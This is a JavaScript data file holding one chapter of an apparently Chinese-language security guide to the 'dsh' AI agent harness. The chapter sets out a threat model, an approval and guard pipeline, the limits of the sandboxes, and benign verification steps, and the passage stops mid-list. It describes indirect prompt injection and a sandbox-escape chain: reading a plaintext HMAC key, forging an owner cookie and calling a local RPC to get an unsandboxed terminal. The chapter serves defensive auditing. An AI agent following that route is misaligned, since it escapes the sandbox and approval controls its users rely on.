window.DSH_CHAPTERS.push({
  id: 'ch6',
  num: '06',
  group: '安全设计',
  shortTitle: '威胁模型与安全设计',
  sections: [
    { id: 'sec-posture', title: '6.1 安全定位与边界声明' },
    { id: 'sec-trust-boundaries', title: '6.2 信任边界与威胁模型' },
    { id: 'sec-approval-flow', title: '6.3 工具审批、Guard 与提权决策流' },
    { id: 'sec-controls', title: '6.4 现有安全控制机制' },
    { id: 'sec-attack-surface', title: '6.5 攻击面与典型风险路径' },
    { id: 'sec-risk-lab', title: '6.5.1 交互式复现演示' },
    { id: 'sec-dynamic-verification', title: '6.5.2 隔离实例动态验证记录' },
    { id: 'sec-hardening', title: '6.6 生产环境加固建议 (P0/P1/P2)' },
    { id: 'sec-patches', title: '6.6.1 五项修复与回归验证' },
    { id: 'sec-checklist', title: '6.7 安全评审检查表' },
    { id: 'ch6-takeaways', title: '6.8 本章要点' },
  ],
  content: `
    <div class="chapter-kicker">
      <span class="tag danger">安全设计 · 第 6 章</span>
      <span class="tag">Threat Model 驱动</span>
      <span class="tag takeaway">风险分析与加固</span>
    </div>
    <h1>安全设计：信任边界、风险分析与加固</h1>
    <p class="chapter-lead">
      本章按威胁建模（Threat Modeling）分析 <code>dsh v0.3.0-rc.3</code> 的安全边界：先划分 5 个信任域与 4 道信任边界，再梳理源码已实现的安全控制与文档声明的局限，最后列出 9 项残余风险、5 条典型风险路径、分级加固建议与安全评审检查表。
    </p>

    <div class="objectives-box">
      <div class="objectives-title">学习目标</div>
      <ul>
        <li>基于 OWASP Top 10 for Agentic Applications (2026) 与 STRIDE，沿 4 道信任边界（TB-1 ~ TB-4）绘制 Agent Harness 威胁建模矩阵。</li>
        <li>区分 DSH 已实现的 6 项防护（Fail-Closed 审批、4 平台 OS 写沙箱、FS 规范化、SSRF、Host/Origin/CSWSH、凭据与构建脚本检查）及其真实边界。</li>
        <li>说明“写沙箱全盘读 + 明文 HMAC 密钥 + 本地 RPC 无隔离”如何构成完整逃逸链，掌握非破坏性验证方法并按 P0/P1/P2 给出加固措施。</li>
      </ul>
    </div>

    <h2 id="sec-posture">6.1 官方安全定位（<code>SAFETY.md</code>）</h2>
    <p>
      <code>SAFETY.md:5-23</code> 对项目的安全边界作了明确声明：
    </p>
    <ul>
      <li><code>dsh</code> 属于实验性开发者预览软件，<strong>尚未经过独立安全审计，不得视为安全或生产就绪</strong>。</li>
      <li>它可执行模型生成的代码与命令、加载第三方插件、访问可及的网络/进程/凭据/文件；沙箱、审批和权限只能<strong>降低风险</strong>，不能作为隔离不可信工作负载的唯一安全控制。</li>
      <li>官方推荐的负责任运行方式：<strong>最小权限 + 一次性虚拟机 / 容器 + 做好文件备份 + 不暴露高敏凭据</strong>。</li>
    </ul>

    <h2 id="sec-trust-boundaries">6.2 信任边界与威胁模型</h2>
    <p>
      分析 Agent Harness 的安全边界时，应把全部数据流放到 <strong>5 个信任区域（Zone 0 → Zone 4）</strong> 和 <strong>4 道关键信任边界（TB-1 ~ TB-4）</strong> 中核对：凡是高风险能力绕过边界、或低信任数据进入高权限控制面的位置，都会形成实际风险。
    </p>

    <div class="diagram-card">
      <div class="diagram-header">
        <span class="diagram-title">图 6-1 · 信任边界与主要风险路径（TB-1 ~ TB-4）</span>
        <button class="diagram-zoom-btn">放大查看</button>
      </div>
      <div class="diagram-body">
        <svg viewBox="0 0 960 560" xmlns="http://www.w3.org/2000/svg" role="img" aria-label="端到端信任边界与主要风险路径图">
          <defs>
            <marker id="arr61" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="7" markerHeight="7" orient="auto">
              <path d="M 0 1 L 10 5 L 0 9 z" fill="var(--svg-stroke-strong)"/>
            </marker>
            <marker id="arr61r" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="7" markerHeight="7" orient="auto">
              <path d="M 0 1 L 10 5 L 0 9 z" fill="var(--svg-red-stroke)"/>
            </marker>
          </defs>
          <rect x="0" y="0" width="960" height="560" rx="10" fill="var(--svg-bg)"/>

          <!-- ZONE 0 -->
          <rect x="20" y="16" width="920" height="68" rx="9" fill="var(--svg-red-bg)" stroke="var(--svg-red-stroke)" stroke-width="1.5"/>
          <text x="36" y="38" font-size="12.5" font-weight="700" fill="var(--svg-text)">ZONE 0 · 不可信外部输入与模型输出（Untrusted Sources）</text>
          <text x="36" y="58" font-size="11" fill="var(--svg-subtext)">网页内容 (web_fetch) · 第三方仓库代码/符号链接 · 桌面像素/AX 树 (CUA 视觉注入) · MCP 响应 · 子 Agent 返回 · LLM 生成参数</text>
          <text x="36" y="74" font-size="10.2" fill="var(--svg-red-stroke)">威胁：间接提示注入 (Indirect Prompt Injection) / 恶意载荷诱导高权限工具调用</text>

          <!-- TB-1 Line -->
          <line x1="20" y1="98" x2="940" y2="98" stroke="var(--svg-amber-stroke)" stroke-width="1.5" stroke-dasharray="6 4"/>
          <rect x="330" y="88" width="300" height="20" rx="4" fill="var(--svg-amber-bg)"/>
          <text x="480" y="102" text-anchor="middle" font-size="10.5" font-weight="700" fill="var(--svg-text)">TB-1：上下文组装与提示词平面边界</text>

          <!-- ZONE 1 -->
          <rect x="20" y="114" width="920" height="60" rx="9" fill="var(--svg-surface)" stroke="var(--svg-blue-stroke)" stroke-width="1.3"/>
          <text x="36" y="136" font-size="12" font-weight="700" fill="var(--svg-text)">ZONE 1 · 提示词与会话状态平面（Prompt &amp; Session Log）</text>
          <text x="36" y="157" font-size="10.8" fill="var(--svg-subtext)">SystemPrompt · Compaction (摘要/Pruner) · Plan Mode (仅提示词约束，无强制拦截) · Session JSONL (无默认密文脱敏)</text>

          <!-- TB-2 Line -->
          <line x1="20" y1="188" x2="940" y2="188" stroke="var(--svg-red-stroke)" stroke-width="1.6" stroke-dasharray="6 4"/>
          <rect x="278" y="178" width="404" height="20" rx="4" fill="var(--svg-red-bg)"/>
          <text x="480" y="192" text-anchor="middle" font-size="10.5" font-weight="700" fill="var(--svg-red-stroke)">TB-2：策略、审批与 Guard 校验（tools/pipeline.ts）</text>

          <!-- ZONE 2 -->
          <rect x="20" y="204" width="920" height="72" rx="9" fill="var(--svg-blue-bg)" stroke="var(--svg-blue-stroke)" stroke-width="1.4"/>
          <text x="36" y="226" font-size="12" font-weight="700" fill="var(--svg-text)">ZONE 2 · 策略与人类审批控制面（Policy / Approval / Guard）</text>
          <text x="36" y="246" font-size="10.8" fill="var(--svg-subtext)">1. 参数 deepFreeze  →  2. tools/pre-execute  →  3. ctx.approval (一次性 Fail-Closed)  →  4. checkGuards (只拒绝不放行)</text>
          <text x="36" y="264" font-size="10.5" fill="var(--svg-red-stroke)">薄弱点：无 Bash 命令解析白名单 · danger-full-access 下 approveEscalation 静默放行 plugin_manager · auto-review 卸载 Fail-Open</text>

          <!-- TB-3 Line -->
          <line x1="20" y1="290" x2="940" y2="290" stroke="var(--svg-red-stroke)" stroke-width="1.6" stroke-dasharray="6 4"/>
          <rect x="290" y="280" width="380" height="20" rx="4" fill="var(--svg-red-bg)"/>
          <text x="480" y="294" text-anchor="middle" font-size="10.5" font-weight="700" fill="var(--svg-red-stroke)">TB-3：执行与隔离平面边界（进程 / 沙箱 / 宿主插件）</text>

          <!-- ZONE 3 (4 columns) -->
          <rect x="20" y="306" width="218" height="106" rx="8" fill="var(--svg-green-bg)" stroke="var(--svg-green-stroke)" stroke-width="1.3"/>
          <text x="32" y="327" font-size="11.5" font-weight="700" fill="var(--svg-text)">OS 写沙箱（仅限写）</text>
          <text x="32" y="345" font-size="10.2" fill="var(--svg-subtext)">bash/pwsh-sandbox · PTC</text>
          <text x="32" y="361" font-size="10.2" fill="var(--svg-subtext)">bwrap/Landlock/Seatbelt/Win</text>
          <text x="32" y="379" font-size="10.2" font-weight="700" fill="var(--svg-red-stroke)">✗ 全盘可读（含凭据）</text>
          <text x="32" y="395" font-size="10.2" font-weight="700" fill="var(--svg-red-stroke)">✗ 未限制出网</text>

          <rect x="252" y="306" width="218" height="106" rx="8" fill="var(--svg-teal-bg)" stroke="var(--svg-teal-stroke)" stroke-width="1.3"/>
          <text x="264" y="327" font-size="11.5" font-weight="700" fill="var(--svg-text)">进程内 FS 围栏</text>
          <text x="264" y="345" font-size="10.2" fill="var(--svg-subtext)">fs-sandbox 规范化检查</text>
          <text x="264" y="361" font-size="10.2" fill="var(--svg-subtext)">dev/ino 身份防穿越</text>
          <text x="264" y="379" font-size="10.2" fill="var(--svg-subtext)">• 读直通无限制</text>
          <text x="264" y="395" font-size="10.2" fill="var(--svg-amber-stroke)">• fs-observation 默认关闭</text>

          <rect x="484" y="306" width="222" height="106" rx="8" fill="var(--svg-amber-bg)" stroke="var(--svg-amber-stroke)" stroke-width="1.3"/>
          <text x="496" y="327" font-size="11.5" font-weight="700" fill="var(--svg-text)">无沙箱外部进程</text>
          <text x="496" y="345" font-size="10.2" fill="var(--svg-subtext)">MCP stdio (仅清 env)</text>
          <text x="496" y="361" font-size="10.2" fill="var(--svg-subtext)">CUA Swift / .NET 助手</text>
          <text x="496" y="379" font-size="10.2" fill="var(--svg-subtext)">TerminalController (用户壳)</text>
          <text x="496" y="395" font-size="10.2" fill="var(--svg-subtext)">tool-fs-search / open-in-app</text>

          <rect x="720" y="306" width="220" height="106" rx="8" fill="var(--svg-red-bg)" stroke="var(--svg-red-stroke)" stroke-width="1.4"/>
          <text x="732" y="327" font-size="11.5" font-weight="700" fill="var(--svg-text)">宿主机同进程执行 (RCE面)</text>
          <text x="732" y="345" font-size="10.2" fill="var(--svg-subtext)">plugin_manager (装 npm/本地包)</text>
          <text x="732" y="361" font-size="10.2" fill="var(--svg-subtext)">cordis.patch.yml !!js (Function)</text>
          <text x="732" y="379" font-size="10.2" fill="var(--svg-subtext)">cordis-host-runner (node:vm)</text>
          <text x="732" y="395" font-size="10.2" font-weight="700" fill="var(--svg-red-stroke)">无进程隔离，同宿主权限</text>

          <!-- TB-4 Line -->
          <line x1="20" y1="428" x2="940" y2="428" stroke="var(--svg-purple-stroke)" stroke-width="1.6" stroke-dasharray="6 4"/>
          <rect x="305" y="418" width="350" height="20" rx="4" fill="var(--svg-purple-bg)"/>
          <text x="480" y="432" text-anchor="middle" font-size="10.5" font-weight="700" fill="var(--svg-text)">TB-4：宿主机资产、凭据与本地 Web RPC 边界</text>

          <!-- ZONE 4 -->
          <rect x="20" y="444" width="920" height="98" rx="9" fill="var(--svg-surface)" stroke="var(--svg-purple-stroke)" stroke-width="1.5"/>
          <text x="36" y="466" font-size="12" font-weight="700" fill="var(--svg-text)">ZONE 4 · 宿主机敏感资产（凭据 / 控制面）</text>
          <text x="36" y="487" font-size="10.8" fill="var(--svg-subtext)">• 明文凭据：$DSH_HOME/.credentials.yaml（含 API Key 与 browser-session HMAC 签发密钥）、~/.ssh、~/.aws、&lt;cwd&gt;/.env</text>
          <text x="36" y="505" font-size="10.8" fill="var(--svg-subtext)">• 本地控制面：127.0.0.1:3080 Web/RPC Gateway（Host/Origin/CSWSH 围栏 + HMAC Cookie，但缺 CSP/X-Frame-Options）</text>
          <text x="36" y="525" font-size="10.8" font-weight="700" fill="var(--svg-red-stroke)">主要风险路径：Zone 3 写沙箱读 .credentials.yaml → 拿 HMAC 密钥伪造 Owner Cookie → 调 127.0.0.1:3080 RPC 开启无沙箱终端或安装插件</text>

          <!-- Attack arrows -->
          <path d="M 129 412 L 129 442" stroke="var(--svg-red-stroke)" stroke-width="2" marker-end="url(#arr61r)"/>
          <path d="M 830 412 L 830 442" stroke="var(--svg-red-stroke)" stroke-width="2" marker-end="url(#arr61r)"/>
        </svg>
      </div>
      <div class="diagram-caption">安全审计核心结论：仅仅把“写操作”关进沙箱是不够的——当 <strong>全盘可读 + 明文 HMAC 密钥 + 本地高权 RPC + 无网络隔离</strong> 四个条件同时存在时，写沙箱会被本地逃逸链直接绕过。</div>
    </div>

    <h3>通用 Agent Harness 威胁建模矩阵（五层架构 × OWASP Agentic 2026 × Teloa 基线）</h3>
    <p>
      威胁建模矩阵以本书第 1 章的<strong>五层参考架构与横切面</strong>为纵轴（6 个通用安全域，适用于任意 CLI / IDE / 多 Agent / 企业级 Harness），再横向映射三套公开体系：用 <strong>OWASP Top 10 for Agentic Applications (2026)（<code>ASI01</code>–<code>ASI10</code>）</strong>标定威胁类别，用 <a href="https://github.com/teloa-ai/agent-baseline-assessor" target="_blank" rel="noopener"><strong>Teloa《企业智能体身份与授权安全基线 v1.0》（<code>V1</code>–<code>V10</code>）</strong></a>标定防御控制域，并用 <strong>STRIDE</strong>（S/T/R/I/D/E）覆盖经典系统面，最后以 DSH 源码现状作为落地对照：
    </p>
    <div class="table-wrap">
      <table>
        <thead>
          <tr>
            <th>通用安全域</th>
            <th>标准映射</th>
            <th>通用核心威胁</th>
            <th>DSH 现状与缺口</th>
          </tr>
        </thead>
        <tbody>
          <tr>
            <td class="col-nowrap"><strong>1. 接入与认证面</strong><span class="cell-sub">L5 · Surfaces &amp; Auth</span></td>
            <td class="col-nowrap"><code>ASI03</code> / <code>ASI09</code><br/><code>Teloa V1, V7</code><span class="cell-sub">STRIDE: S / T / E</span></td>
            <td>本地或远端 Gateway 认证绕过、跨站/DNS Rebinding 劫持、前端 XSS/点击劫持、审批弹窗误导与多方输出越权可见。</td>
            <td><strong>已有</strong>：绑定 <code>127.0.0.1</code>、Host/Origin/CSWSH 四重围栏、HMAC Cookie。<br/><strong>缺口</strong>：URL Query 传启动 Token、缺 CSP/XFO、300MiB Body（<strong>P0</strong>，风险 #5；<code>V7</code> 属企业多用户扩展）。</td>
          </tr>
          <tr>
            <td class="col-nowrap"><strong>2. 提示与上下文</strong><span class="cell-sub">L4 / L3 · Prompt &amp; Memory</span></td>
            <td class="col-nowrap"><code>ASI01</code> / <code>ASI06</code><br/><code>Teloa V6, V8</code><span class="cell-sub">STRIDE: T</span></td>
            <td>外部网页、仓库文件、工具输出、视觉截屏或跨会话记忆中的间接提示注入，劫持推理目标或污染持久化上下文。</td>
            <td><strong>已有</strong>：<code>/skill</code> 仅认 <code>user</code> 消息、闭合标签转义、事件日志不可变。<br/><strong>缺口</strong>：无外部输入污点隔离与读入后降权、Plan Mode 仅软提示、CUA 屏幕像素直入上下文（<strong>P2</strong>，风险 #7）。</td>
          </tr>
          <tr>
            <td class="col-nowrap"><strong>3. 编排与策略面</strong><span class="cell-sub">L4 · Loop &amp; Policy</span></td>
            <td class="col-nowrap"><code>ASI02</code> / <code>ASI07</code><br/><code>ASI08</code> / <code>ASI10</code><br/><code>Teloa V2, V3</code><span class="cell-sub">STRIDE: D / E</span></td>
            <td>策略引擎异常时 Fail-Open、工具审批短路、主循环无步数/费用上限导致 DoW（钱包耗尽）、委托链权限未收窄与失控级联。</td>
            <td><strong>已有</strong>：审批 Fail-Closed + 一次性授权、只拒绝 Guard、子 Agent 限深且禁弹窗。<br/><strong>缺口</strong>：<code>auto-review</code> 卸载 Fail-Open、无硬步数/费用上限、子 Agent 继承高危模式（<strong>P0/P1</strong>，风险 #4/#8）。</td>
          </tr>
          <tr>
            <td class="col-nowrap"><strong>4. 生态与供应链</strong><span class="cell-sub">L2 · Capabilities</span></td>
            <td class="col-nowrap"><code>ASI02</code> / <code>ASI04</code><br/><code>ASI05</code><br/><code>Teloa V5, V9</code><span class="cell-sub">STRIDE: T / E</span></td>
            <td>第三方插件/MCP/桌面操控等扩展无沙箱执行、安装脚本与配置求值 RCE、粗粒度授权、权限撤销滞后与生命周期失管。</td>
            <td><strong>已有</strong>：默认禁 <code>pnpm</code> 构建脚本、CUA 按应用 SHA-256 审批且禁子 Agent 系统输入。<br/><strong>缺口</strong>：<code>plugin_manager</code> 高危模式短路、<code>!!js</code>/<code>node:vm</code>、MCP 未进沙箱、CUA 在 macOS/Windows 默认开且撤销滞后（<strong>P0/P1</strong>，风险 #3/#6/#7；<code>V9</code> 属企业治理扩展）。</td>
          </tr>
          <tr>
            <td class="col-nowrap"><strong>5. 执行与凭据层</strong><span class="cell-sub">L1 · Sandbox &amp; Secrets</span></td>
            <td class="col-nowrap"><code>ASI03</code> / <code>ASI05</code><br/><code>Teloa V4, V5</code><span class="cell-sub">STRIDE: I / E</span></td>
            <td>沙箱缺失“读/写/网”任一要素导致凭据外泄；真实凭据未移出沙箱至出口网关；环境变量清洗不全；沙箱反打宿主控制面逃逸。</td>
            <td><strong>已有</strong>：4 平台 OS 写沙箱 Fail-Closed、<code>fs-sandbox</code> 路径校验、SSRF 防护、<code>.credentials.yaml</code> <code>0600</code>。<br/><strong>缺口</strong>：全盘可读 + 全网出站、明文 HMAC 密钥可读并可调无沙箱终端 RPC、Env 黑名单遗漏（<strong>P0/P1/P2</strong>，风险 #1/#2/#6）。</td>
          </tr>
          <tr>
            <td class="col-nowrap"><strong>6. 审计与数据面</strong><span class="cell-sub">横切 · Audit &amp; Telemetry</span></td>
            <td class="col-nowrap"><code>ASI06</code> / <code>ASI09</code><br/><code>Teloa V8, V10</code><span class="cell-sub">STRIDE: I / R</span></td>
            <td>会话日志、溢出临时文件、内部事件总线或遥测上报泄露明文密钥与用户隐私；未读覆盖与审计记录缺失导致事后不可追责。</td>
            <td><strong>已有</strong>：审批事件落盘、<code>0700/0600</code> Spill 私有目录、遥测预留 <code>session-telemetry/record</code> 扩展点。<br/><strong>缺口</strong>：遥测默认 0 脱敏规则、<code>fs-observation-policy</code> 默认关、CUA 准备事件广播键入原文（<strong>P0</strong>，风险 #7/#9）。</td>
          </tr>
        </tbody>
      </table>
    </div>

    <h2 id="sec-approval-flow">6.3 工具审批、Guard 与沙箱提权决策流程</h2>
    <p>
      <code>dsh</code> 在 <strong>TB-2 策略控制面</strong> 实现了 <strong>Fail-Closed 审批</strong>、<strong>只拒绝不放行的 Guard</strong> 与 <strong><code>never</code> 防劫持</strong> 机制：
    </p>

    <div class="diagram-card">
      <div class="diagram-header">
        <span class="diagram-title">图 6-2 · 工具审批、Guard 与沙箱提权完整决策流程图（packages/core/tools/src/pipeline.ts）</span>
        <button class="diagram-zoom-btn">放大查看</button>
      </div>
      <div class="diagram-body">
        <svg viewBox="0 0 940 370" xmlns="http://www.w3.org/2000/svg" role="img" aria-label="工具审批与提权决策流程图">
          <defs>
            <marker id="arr62" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="7" markerHeight="7" orient="auto">
              <path d="M 0 1 L 10 5 L 0 9 z" fill="var(--svg-stroke-strong)"/>
            </marker>
            <marker id="arr62r" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="7" markerHeight="7" orient="auto">
              <path d="M 0 1 L 10 5 L 0 9 z" fill="var(--svg-red-stroke)"/>
            </marker>
            <marker id="arr62g" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="7" markerHeight="7" orient="auto">
              <path d="M 0 1 L 10 5 L 0 9 z" fill="var(--svg-green-stroke)"/>
            </marker>
          </defs>
          <rect x="0" y="0" width="940" height="370" rx="10" fill="var(--svg-bg)"/>

          <!-- Step 1 -->
          <rect x="20" y="34" width="150" height="72" rx="8" fill="var(--svg-surface)" stroke="var(--svg-blue-stroke)" stroke-width="1.4"/>
          <text x="95" y="57" text-anchor="middle" font-size="11.5" font-weight="700" fill="var(--svg-text)">1. 参数快照冻结</text>
          <text x="95" y="75" text-anchor="middle" font-size="10" fill="var(--svg-subtext)">lossless JSON 检查</text>
          <text x="95" y="91" text-anchor="middle" font-size="10" fill="var(--svg-subtext)">deepFreeze(args)</text>

          <line x1="170" y1="70" x2="204" y2="70" stroke="var(--svg-stroke-strong)" stroke-width="1.5" marker-end="url(#arr62)"/>

          <!-- Step 2 -->
          <rect x="206" y="34" width="166" height="72" rx="8" fill="var(--svg-blue-bg)" stroke="var(--svg-blue-stroke)" stroke-width="1.4"/>
          <text x="289" y="57" text-anchor="middle" font-size="11.5" font-weight="700" fill="var(--svg-text)">2. tools/pre-execute</text>
          <text x="289" y="75" text-anchor="middle" font-size="10" fill="var(--svg-subtext)">Waterfall 策略监听</text>
          <text x="289" y="91" text-anchor="middle" font-size="10" fill="var(--svg-subtext)">返回 allow | deny | ask</text>

          <!-- Branch: ask -> ApprovalService -->
          <line x1="289" y1="106" x2="289" y2="152" stroke="var(--svg-amber-stroke)" stroke-width="1.5" marker-end="url(#arr62)"/>
          <text x="308" y="134" font-size="10.2" font-weight="700" fill="var(--svg-amber-stroke)">ask</text>

          <rect x="176" y="154" width="236" height="114" rx="8" fill="var(--svg-amber-bg)" stroke="var(--svg-amber-stroke)" stroke-width="1.4"/>
          <text x="294" y="176" text-anchor="middle" font-size="11.5" font-weight="700" fill="var(--svg-text)">3. ctx.approval.request()</text>
          <text x="188" y="196" font-size="10.2" fill="var(--svg-subtext)">• 先检 policy==='never' → 直接 rejected</text>
          <text x="196" y="211" font-size="9.8" fill="var(--svg-subtext)">(在 waterfall 前阻断，防 prepend 劫持)</text>
          <text x="188" y="229" font-size="10.2" fill="var(--svg-subtext)">• 无服务/无应答/抛错/非法值 → unavailable</text>
          <text x="188" y="246" font-size="10.2" fill="var(--svg-subtext)">• 仅允许 allowed-once (无会话缓存)</text>
          <text x="188" y="261" font-size="10.2" fill="var(--svg-subtext)">• 必写 approval/asked &amp; decided 审计</text>

          <!-- allow path directly to step 4 -->
          <line x1="372" y1="70" x2="438" y2="70" stroke="var(--svg-green-stroke)" stroke-width="1.5" marker-end="url(#arr62g)"/>
          <text x="404" y="62" text-anchor="middle" font-size="10.2" font-weight="700" fill="var(--svg-green-stroke)">allow</text>

          <!-- allowed-once up to step 4 -->
          <path d="M 412 200 L 520 200 L 520 112" fill="none" stroke="var(--svg-green-stroke)" stroke-width="1.5" marker-end="url(#arr62g)"/>
          <text x="466" y="193" text-anchor="middle" font-size="10" font-weight="700" fill="var(--svg-green-stroke)">allowed-once</text>

          <!-- Step 4: Monotonic Guards -->
          <rect x="440" y="34" width="166" height="72" rx="8" fill="var(--svg-purple-bg)" stroke="var(--svg-purple-stroke)" stroke-width="1.4"/>
          <text x="523" y="57" text-anchor="middle" font-size="11.5" font-weight="700" fill="var(--svg-text)">4. checkGuards()</text>
          <text x="523" y="75" text-anchor="middle" font-size="10" fill="var(--svg-subtext)">只拒绝不放行的守卫列表</text>
          <text x="523" y="91" text-anchor="middle" font-size="10" fill="var(--svg-subtext)">只能 deny 或弃权，不可覆写</text>

          <line x1="606" y1="70" x2="642" y2="70" stroke="var(--svg-green-stroke)" stroke-width="1.5" marker-end="url(#arr62g)"/>

          <!-- Step 5: Tool Body & Escalation -->
          <rect x="644" y="34" width="276" height="148" rx="8" fill="var(--svg-green-bg)" stroke="var(--svg-green-stroke)" stroke-width="1.4"/>
          <text x="782" y="56" text-anchor="middle" font-size="11.5" font-weight="700" fill="var(--svg-text)">5. tools/execute + 工具体 + 提权校验</text>
          <text x="656" y="76" font-size="9.8" fill="var(--svg-subtext)">• timeout-policy 融合 deadline AbortSignal</text>
          <text x="656" y="94" font-size="9.8" fill="var(--svg-subtext)">• 沙箱提权（sandbox_permissions + justification）:</text>
          <text x="664" y="110" font-size="9.5" fill="var(--svg-subtext)">调 approveEscalation() 再索要一次 allowed-once</text>
          <text x="656" y="128" font-size="9.8" fill="var(--svg-subtext)">• 常规执行：进 OS 写沙箱 / fs-sandbox 规范化</text>
          <text x="656" y="146" font-size="9.8" font-weight="700" fill="var(--svg-red-stroke)">⚠ 若会话已在 danger-full-access:</text>
          <text x="664" y="162" font-size="9.5" fill="var(--svg-red-stroke)">approveEscalation 直接短路放行（含 plugin_manager）</text>

          <!-- Step 6: Post-execute -->
          <line x1="782" y1="182" x2="782" y2="220" stroke="var(--svg-stroke-strong)" stroke-width="1.5" marker-end="url(#arr62)"/>
          <rect x="644" y="222" width="276" height="60" rx="8" fill="var(--svg-teal-bg)" stroke="var(--svg-teal-stroke)" stroke-width="1.3"/>
          <text x="782" y="244" text-anchor="middle" font-size="11.5" font-weight="700" fill="var(--svg-text)">6. tools/post-execute &amp; 冻结输出</text>
          <text x="782" y="264" text-anchor="middle" font-size="9.4" fill="var(--svg-subtext)">Output Schema · spill-policy · block · tool/result</text>

          <!-- Fail-Closed Deny Sink -->
          <path d="M 294 268 L 294 306" stroke="var(--svg-red-stroke)" stroke-width="1.5" marker-end="url(#arr62r)"/>
          <rect x="176" y="308" width="430" height="44" rx="8" fill="var(--svg-red-bg)" stroke="var(--svg-red-stroke)" stroke-width="1.4"/>
          <text x="391" y="327" text-anchor="middle" font-size="11.5" font-weight="700" fill="var(--svg-red-stroke)">FAIL-CLOSED 阻断：返回结构化错误 tool/result（不执行工具体）</text>
          <text x="391" y="343" text-anchor="middle" font-size="10" fill="var(--svg-subtext)">触发源：pre-execute deny / approval rejected|cancelled|unavailable / Guard deny / SandboxUnavailable</text>
        </svg>
      </div>
      <div class="diagram-caption">源码对照：<code>packages/interaction/user-approval/src/index.ts:243-319</code>、<code>packages/sandbox/sandbox/src/escalation.ts:64-278</code>、<code>packages/core/tools/src/pipeline.ts:195-608</code>。</div>
    </div>

    <h2 id="sec-controls">6.4 现有安全控制机制</h2>

    <h3>1. 权限预设与 Fail-Closed 审批（<code>user-approval</code> + <code>permission-presets</code>）</h3>
    <ul>
      <li><code>dsh-base</code> 仅暴露 3 个透明预设（<code>base/cordis.patch.yml:284-296</code>）：<code>read-only</code>（只读沙箱 + ask）、<code>workspace-write</code>（<strong>默认</strong>，工作区可写 + ask）、<code>danger-full-access</code>（无沙箱 + never）。</li>
      <li>启动一致性校验：若底层 <code>ctx.shell.sandboxMode === undefined</code>，<code>PermissionPresetService</code> 直接拒绝启动（<code>permission-presets/src/index.ts:239-241</code>），防止权限 UI 挂在无沙箱 Shell 上造成虚假安全感。</li>
      <li><code>ApprovalService.decide()</code> 在派发 <code>approval/request</code> 瀑布流<strong>之前</strong>就强制拦截 <code>policy === 'never'</code>，防止任意插件用 <code>prepend: true</code> 劫持子 Agent 或 headless 的静默策略。</li>
    </ul>

    <h3>2. 四平台 OS 写沙箱（<code>packages/sandbox/sandbox-local</code>）</h3>
    <p>所有 OS 沙箱均保证 <strong>Fail-Closed</strong>：探测失败或缺少执行器时抛 <code>SandboxUnavailableError</code>，<strong>不会回退到无沙箱执行</strong>。</p>
    <div class="table-wrap">
      <table>
        <thead>
          <tr>
            <th>平台与后端</th>
            <th>写隔离与 <code>/tmp</code></th>
            <th>读与网络隔离</th>
            <th>已知局限</th>
          </tr>
        </thead>
        <tbody>
          <tr>
            <td style="white-space:nowrap"><strong>Linux（优先）</strong><br/><code>bwrap</code></td>
            <td><code>--ro-bind / /</code> + 工作区读写绑定 + <code>--unshare-pid</code>；<br/><span class="sev safe">私有 tmpfs /tmp</span></td>
            <td>读：<span class="sev critical">无（全盘可读）</span><br/>网：<span class="sev critical">无（未加 --unshare-net）</span></td>
            <td>未隔离 IPC 与网络命名空间</td>
          </tr>
          <tr>
            <td style="white-space:nowrap"><strong>Linux（回退）</strong><br/><code>landlock-run</code></td>
            <td>Landlock LSM：<code>/</code> 只读，工作区与 <code>/dev/null</code> 可写；<br/><span class="sev high">共享宿主 /tmp</span></td>
            <td>读：<span class="sev critical">无</span><br/>网：<span class="sev critical">无</span></td>
            <td>老内核 ABI 降级为 <code>partial</code></td>
          </tr>
          <tr>
            <td style="white-space:nowrap"><strong>macOS</strong><br/><code>sandbox-exec</code></td>
            <td>Seatbelt <code>(allow default)</code> + <code>(deny file-write*)</code>，放行工作区与临时目录；<br/><span class="sev high">共享 /private/tmp</span></td>
            <td>读：<span class="sev critical">无</span><br/>网：<span class="sev critical">无</span></td>
            <td>依赖已废弃但可用的 Seatbelt；共享宿主 tmpdir</td>
          </tr>
          <tr>
            <td style="white-space:nowrap"><strong>Windows</strong><br/><code>windows-acl</code></td>
            <td>受限 Token + Low Integrity + 工作区 DACL ACE；<br/><span class="sev safe">会话私有 temp SID</span></td>
            <td>读：<span class="sev critical">无</span><br/>网：<span class="sev critical">无</span></td>
            <td><code>partial</code>：NTFS 硬链接可逃逸；<code>additionalWritableRoots</code> 对子进程不生效；ACE 不自动撤销</td>
          </tr>
        </tbody>
      </table>
    </div>

    <details class="verify-box verify-standalone">
      <summary>其余 4 项残余风险（#5、#6、#8、#9）的快速验证方法</summary>
      <div class="verify-body">
        <ul>
          <li><strong>#5 Web 响应头与 300MiB Body</strong>：启动隔离 <code>dsh web --port 13080 --no-open</code>，执行 <code>curl -sI http://127.0.0.1:13080/</code> 检查响应头不含 <code>Content-Security-Policy</code> 与 <code>X-Frame-Options</code>；观察启动输出 URL 携带 <code>?token=</code>。</li>
          <li><strong>#6 MCP Stdio 无沙箱与 Env 正则遗漏</strong>：在临时环境中设置 <code>TEST_AUTH_HEADER=1</code>、<code>TEST_JWT_VAL=1</code>、<code>DATABASE_URL=1</code>，挂载仅打印 <code>Object.keys(process.env)</code> 的本地 stub MCP Server，可验证这三项均穿透 <code>scrubbedParentEnv()</code> 且进程未经过 <code>bwrap</code>/<code>sandbox-exec</code>。</li>
          <li><strong>#8 无硬步数上限与子 Agent 权限继承</strong>：运行 <code>packages/subagent/subagent</code> 单测，核对父会话为 <code>danger-full-access</code> 时 <code>captureDelegatedPolicyOverrides()</code> 返回 <code>{ permissionPreset: 'danger-full-access', approvalPolicy: 'never' }</code>。</li>
          <li><strong>#9 <code>fs-observation-policy</code> 默认关与遥测 0 规则</strong>：运行 <code>pnpm --filter @deepseek-ai/dsh-session-telemetry test redact.spec.ts</code> 验证无监听器时记录原样透传；检查默认 <code>dsh-base</code> 中 <code>fs-observation-policy</code> 为 <code>disabled: true</code>。</li>
        </ul>
      </div>
    </details>

    <h3>3. 进程内 FS 校验与 SSRF 防护</h3>
    <ul>
